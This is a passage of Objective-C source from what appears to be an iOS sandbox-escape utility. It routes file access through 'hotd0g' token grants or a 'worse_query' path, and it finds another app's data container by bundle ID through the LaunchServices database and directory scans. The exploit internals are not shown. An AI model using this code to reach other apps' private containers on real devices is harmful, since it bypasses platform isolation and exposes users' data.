        return [NSString stringWithFormat:@"%@，使用 hotd0g：%@", patchNote, wq_hotdog_status()];
    }
    return [NSString stringWithFormat:@"%@；请在设置中选择 hotd0g 载体文件夹", patchNote];
}

- (NSString *)route {
    NSString *pref = [NSUserDefaults.standardUserDefaults stringForKey:@"sandbox.accessRoute"];
    BOOL worse = GTAppGroupIdentifier() != nil && GTWorseQuerySupportedOS();
    if ([pref isEqualToString:@"hotdog"]) return @"hotd0g";
    if ([pref isEqualToString:@"worseQuery"]) return worse ? @"worse_query" : @"none";
    if (worse) return @"worse_query";
    if (wq_hotdog_has_carrier()) return @"hotd0g";
    return @"none";
}

- (NSString *)logText {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gLog = [NSMutableString new];
        gLogLock = [NSLock new];
    });
    [gLogLock lock];
    NSString *text = [gLog copy];
    [gLogLock unlock];
    return text.length ? text : @"(日志为空)";
}

// hotd0g fallback: consume a hotd0g token for the path; keep the handle when
// the target really opens afterwards. GPL-3.0-or-later (see Hotdog.h).
static BOOL GTHotdogGrant(NSString *path) {
    if (!wq_hotdog_supports(path)) return NO;
    int64_t handle = wq_hotdog_token(path);
    if (handle < 0) {
        GTLog(@"hotdog: grant for %@ failed (%lld): %@", path, (long long)handle, wq_hotdog_status());
        return NO;
    }
    if (GTIsDir(path)) return YES;
    NSString *problem = wq_hotdog_identity_problem();
    GTLog(@"hotdog: token consumed but %@ doesn't open (%@)", path, problem ?: @"no reason given");
    if (_extRelease) _extRelease(handle);
    return NO;
}

- (BOOL)grantAccess:(NSString *)path {
    if (GTIsDir(path)) return YES;
    NSString *pref = [NSUserDefaults.standardUserDefaults stringForKey:@"sandbox.accessRoute"] ?: @"auto";
    BOOL worse = GTWorseQuerySupportedOS() && GTAppGroupIdentifier() != nil;
    BOOL preferHotdog = [pref isEqualToString:@"hotdog"];
    if (!preferHotdog && worse) {
        if (GTWorseQueryGrant(path)) return YES;
        if ([pref isEqualToString:@"worseQuery"]) return NO;
    }
    if (![pref isEqualToString:@"worseQuery"] && GTHotdogGrant(path)) return YES;
    if (preferHotdog && worse) return GTWorseQueryGrant(path);
    return NO;
}

#pragma mark - hotd0g helpers

- (NSString *)hotdogStatus { return wq_hotdog_status(); }
- (BOOL)hotdogHasCarrier { return wq_hotdog_has_carrier(); }
- (BOOL)hotdogAvailable { return wq_hotdog_available(); }
- (NSString *)hotdogIdentityProblem { return wq_hotdog_identity_problem(); }
- (BOOL)setHotdogCarrierURL:(NSURL *)url { return wq_hotdog_set_carrier_url(url); }
- (void)resetHotdog { wq_hotdog_reset(); }

- (NSInteger)probeHotdogServiceWithDetail:(NSString **)detail {
    NSTimeInterval seconds = 0;
    NSString *text = nil;
    WQHotdogServiceState state = wq_hotdog_probe_service(&seconds, &text);
    if (detail) *detail = text;
    switch (state) {
        case WQHotdogServiceAnswering: return 0;
        case WQHotdogServiceNotRunning: return 1;
        case WQHotdogServiceNotAnswering: return 2;
        case WQHotdogServiceRefusing: return 3;
        default: return 4;
    }
}

- (NSString *)findContainerForBundleID:(NSString *)bundleID {
    GTLog(@"lookup: %@ on %@", bundleID, NSProcessInfo.processInfo.operatingSystemVersionString);

    // 1. Remembered container from an earlier run.
    NSString *cached = [NSUserDefaults.standardUserDefaults stringForKey:kContainerCacheKey];
    if (cached.length) {
        if ([GTReadContainerIdentifier(cached) isEqualToString:bundleID]) {
            GTLog(@"lookup: remembered container %@", cached);
            return cached;
        }
        GTLog(@"lookup: remembered container no longer matches; forgetting it");
        [NSUserDefaults.standardUserDefaults removeObjectForKey:kContainerCacheKey];
    }

    // 2. LaunchServices database: bundle id -> container path directly.
    NSUserDefaults *defaults = NSUserDefaults.standardUserDefaults;
    NSString *storePath = [defaults stringForKey:kStoreCacheKey];
    if (storePath.length && access(storePath.fileSystemRepresentation, F_OK) != 0 && errno == ENOENT) {
        GTLog(@"store: remembered database is gone; rediscovering it");
        [defaults removeObjectForKey:kStoreCacheKey];
        storePath = nil;
    }
    if (!storePath.length) {
        self.progressText = @"正在定位系统应用数据库…";
        storePath = GTFindLSStore();
        self.progressText = nil;
        if (storePath.length) [defaults setObject:storePath forKey:kStoreCacheKey];
    }
    if (storePath.length) {
        CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();
        NSData *store = GTLoadLSStore(storePath);
        if (store) {
            NSString *container = GTNormalizePath(GTContainerFromLSStore(store, bundleID));
            if (container.length) {
                GTLog(@"store: %@ maps to %@ (%.2f s)", bundleID, container,
                      CFAbsoluteTimeGetCurrent() - started);
                NSString *ident = GTReadContainerIdentifier(container);
                if ([ident isEqualToString:bundleID]) {
                    [defaults setObject:container forKey:kContainerCacheKey];
                    return container;
                }
                if (!ident.length) {
                    GTLog(@"store: using the mapping without attribute confirmation");
                    [defaults setObject:container forKey:kContainerCacheKey];
                    return container;
                }
                GTLog(@"store: the mapping at %@ is for %@; ignoring it", container, ident);
            }
        } else {
            GTLog(@"store: couldn't read the database at %@", storePath);
        }
    }

    // 3. List the parent (works when the parent itself can be granted).
    [self grantAccess:kContainerParent];
    NSError *listError = nil;
    NSArray<NSString *> *names = [NSFileManager.defaultManager contentsOfDirectoryAtPath:kContainerParent error:&listError];
    if (names) {
        GTLog(@"lookup: listing the parent gives %lu entries", (unsigned long)names.count);
        for (NSString *name in names) {
            if (name.length != 36) continue;
            if (![[[NSUUID alloc] initWithUUIDString:name] isKindOfClass:NSUUID.class]) continue;
            NSString *path = [kContainerParent stringByAppendingPathComponent:name];
            if ([GTReadContainerIdentifier(path) isEqualToString:bundleID]) {
                GTLog(@"lookup: found %@ by listing", path);
                [NSUserDefaults.standardUserDefaults setObject:path forKey:kContainerCacheKey];
                return path;
            }
        }
    } else {
        GTLog(@"lookup: listing the parent failed (%@)", listError.localizedDescription ?: GTErrno(errno));
    }

    // 4. Object-id scan (newest first, stops at the first match).
    self.progressText = @"正在扫描应用容器…";
    NSString *found = GTScanForContainer(bundleID, ^(int64_t done, int64_t total) {
        if (total > 0) {
            self.progressText = [NSString stringWithFormat:@"正在扫描应用容器… %lld%%", (long long)(done * 100 / total)];
        }
    });
    self.progressText = nil;
    if (found) {
        [NSUserDefaults.standardUserDefaults setObject:found forKey:kContainerCacheKey];
        return found;
    }
    GTLog(@"lookup: %@ not found", bundleID);
    return nil;
}

@end
